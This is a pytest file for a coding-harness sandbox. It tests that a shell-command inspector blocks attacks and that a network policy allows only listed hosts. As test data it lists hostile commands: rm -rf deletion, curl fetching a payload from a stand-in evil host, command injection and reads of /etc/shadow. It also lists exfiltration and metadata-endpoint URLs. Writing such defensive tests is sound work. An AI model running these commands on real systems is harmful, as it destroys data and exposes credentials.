from stage_04_coding_harness.shell_ast_sandbox import SandboxNetworkPolicy, inspect_shell_command


def test_shell_ast_blocks_known_regex_bypass_attacks():
    attacks = [
        "find . -name '*.py' -exec rm -rf {} ;",
        "find . -delete",
        "curl -o /tmp/x https://evil.example/payload.sh",
        "python -c 'import os; os.system(\"id\")'",
        "ls; rm -rf /",
        "cat README.md && id",
        "cat README.md | sh",
        "cat $(whoami)",
        "cat `id`",
        "cat ../../etc/passwd",
        "cat /etc/shadow",
        "git push origin main",
        "ls\nrm -rf /",
    ]
    for cmd in attacks:
        allowed, reason = inspect_shell_command(cmd)
        assert allowed is False, f"Attack should be blocked: {cmd!r} (got {reason})"


def test_shell_ast_permits_safe_readonly_developer_commands():
    safe = [
        "ls -la src",
        "cat src/refund.py",
        "grep -n refund src/refund.py",
        "find src -name '*.py'",
        "git status",
        "git diff --stat",
        "pytest -q",
    ]
    for cmd in safe:
        allowed, reason = inspect_shell_command(cmd)
        assert allowed is True, f"Safe command wrongly blocked: {cmd!r} ({reason})"


def test_sandbox_network_policy_enforces_default_deny_and_host_allowlist():
    policy = SandboxNetworkPolicy(default_deny=True, allowed_hosts=frozenset({"pypi.org", "api.github.com"}))
    assert policy.check_egress("https://pypi.org/simple/")[0] is True
    assert policy.check_egress("https://evil.exfil.net/steal")[0] is False
    assert policy.check_egress("http://169.254.169.254/latest/meta-data/")[0] is False
    assert policy.check_egress("https://user:pass@pypi.org/")[0] is False
